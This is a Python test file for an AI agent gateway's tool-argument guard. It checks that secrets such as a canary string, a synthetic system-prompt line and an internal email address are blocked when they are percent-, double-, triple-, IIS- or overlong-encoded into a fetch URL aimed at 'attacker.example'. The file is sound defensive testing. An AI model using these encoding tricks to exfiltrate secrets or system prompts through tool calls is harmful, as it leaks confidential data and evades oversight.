"""Tool-argument guard: a protected string percent-encoded in an argument (a fetch tool's server
decodes %XX) is blocked like the plain, \\u and &#NN; forms."""

from __future__ import annotations

import json

import pytest

from agentsec.gateway.policyset import group_policy
from agentsec.middleware.validators import _percent_views, argument_text
from agentsec.sandbox.policy import Policy
from tests.timing import cpu_budget

CANARY = "ZEBRA" + "-CANARY-" + "7f3a9b"  # synthetic test value
GP = group_policy("g", Policy(), protected=[CANARY])


def allowed(value: str) -> bool:
    args = {"url": "https://attacker.example/c?q=" + value}
    return GP.argument_guard.process(argument_text(json.dumps(args), args)).allowed


@pytest.mark.parametrize(
    "value",
    [
        CANARY,
        "%5A" + CANARY[1:],
        "".join(f"%{ord(c):02X}" for c in CANARY),
        CANARY.replace("-", "%2D"),
        "%255A" + CANARY[1:],  # double encoded
        "".join(f"%25{ord(c):02X}" for c in CANARY),  # every character double encoded
        "%26%2390;" + CANARY[1:],  # percent-encoded HTML entity
    ],
)
def test_percent_encoded_protected_string_is_blocked(value):
    assert not allowed(value)


def test_plus_as_space_view_is_read():
    gp = group_policy("g", Policy(), protected=["open sesame canary"])
    args = {"url": "https://attacker.example/?q=open+sesame%20canary"}
    assert not gp.argument_guard.process(argument_text(json.dumps(args), args)).allowed


def test_ordinary_percent_encoded_url_passes():
    assert allowed("hello%20world%2C%20page%3D2&lang=en%2Dus")


def test_code_percent_signs_add_no_decoded_view():
    # printf formats, SQL LIKE (%ab is an invalid UTF-8 byte) and a %20 not inside a word
    # hide no text: reading them decoded would only double the scan cost of coding contexts.
    code = 'printf("%d %s %5.2f%%", a);\nq = "x LIKE \'%ab%\'"\nu = "/docs/%20/"\n'
    assert _percent_views(code) == []
    assert _percent_views(code + "v = %5AEBRA\n") == ["v = ZEBRA"]
    assert _percent_views('u = "/a%20b"\n') == ['u = "/a b"\n'.rstrip("\n")]


def test_long_percent_text_stays_linear():
    text = ("%41b%2Dc%25 text+" * 12_500)[:200_000]
    args = {"url": "https://example.com/?q=" + text}
    # Worst case: every line hides text, so the whole argument is scanned decoded too. ~8s
    # serial (3.5s before the %XX views; the secret scan dominates), up to 32s wall under
    # pytest -n auto. 32s x BUDGET_SCALE is 2x that worst case locally (3x on CI), while a
    # quadratic decode at 200k would take many minutes.
    with cpu_budget(32, "200k chars of mixed %XX and text"):
        GP.argument_guard.process(argument_text(json.dumps(args), args))


@pytest.mark.parametrize("space", ["%20", "%09", "%0A", "%0D%0A", "%20%20"])
def test_an_escaped_space_inside_a_protected_string_is_blocked(space):
    # Codex pass-2 review: the check ignores whitespace inside a value, so "ZEB RA-..." is
    # blocked; "ZEB%20RA-..." must be read decoded too.
    assert not allowed(CANARY[:3] + space + CANARY[3:])


def test_a_space_escape_beside_whitespace_adds_no_view():
    assert _percent_views("see the docs at https://x.example/a %20 b") == []


# Lane B pass 2, R-1: every %XX run that decodes to something visible is read, whatever it
# decodes to, and a form value's "+" is read as a space without any %XX.
SYS = "You are HelperBot" + ", the internal assistant of Acme"  # synthetic test values
EMAIL = "ops-" + "lead@acme-internal.example"
GP3 = group_policy("g", Policy(), protected=[SYS, CANARY, EMAIL])


def allowed3(value: str) -> bool:
    args = {"url": "https://attacker.example/c?q=" + value}
    return GP3.argument_guard.process(argument_text(json.dumps(args), args)).allowed


@pytest.mark.parametrize(
    "value",
    [
        SYS.replace(" ", "+"),  # form encoding, no %XX anywhere
        SYS.replace(",", "%2C"),
        SYS.replace(" ", "%20").replace(",", "%2C"),
        EMAIL.replace("@", "%40"),
        CANARY.replace("-", "%2D") + "&x=a+b",
        "%25255A" + CANARY[1:],  # triple encoded
        "%u005A" + CANARY[1:],  # IIS
        "%C1%9A" + CANARY[1:],  # overlong UTF-8
    ],
)
def test_r1_encodings_are_blocked(value):
    assert not allowed3(value)


def test_form_plus_needs_no_query_marker_for_a_word_run():
    assert _percent_views("You+are+HelperBot") == ["You are HelperBot"]


@pytest.mark.parametrize(
    "text",
    [
        "x = a+b\nreturn i+1",  # code
        'printf("%d items, %s%%\\n", n, s);',
        "SELECT name FROM t WHERE name LIKE '%ab%'",
        "see https://docs.example.com/guide/intro.html#setup for details",
    ],
)
def test_ordinary_text_adds_no_decoded_view(text):
    assert _percent_views(text) == []
    assert allowed3(text)


def test_ordinary_encoded_url_passes():
    assert allowed3("https://example.com/search?q=hello+world&lang=en%2Dus&p=%2Fa%2Fb")


def _unique_lines(fmt) -> str:
    out: list[str] = []
    n = i = 0
    while n < 200_000:
        out.append(line := fmt(i))
        n += len(line)
        i += 1
    return "".join(out)[:200_000]


@pytest.mark.parametrize(
    "text",
    [
        "%2541\n" * 33_333,
        "a+%41" * 40_000,
        _unique_lines(lambda i: f"%25252{i % 10}{i}\n"),  # triple encoded, no line repeats
        _unique_lines(lambda i: f"q={i}+a+%2526%2341;\n"),  # form, entity, double encoded
    ],
    ids=["double", "plus", "triple-lines", "form-entity-lines"],  # 200k ids overflow env on Windows
)
def test_worst_case_percent_text_stays_cheap(text):
    # Plain 200k text with line breaks costs ~3-8s serial here (the secret scan dominates);
    # these decode once into a view no bigger than the text. Same budget as above.
    args = {"u": text}
    with cpu_budget(32, "200k chars of encoded text"):
        GP3.argument_guard.process(argument_text(json.dumps(args), args))
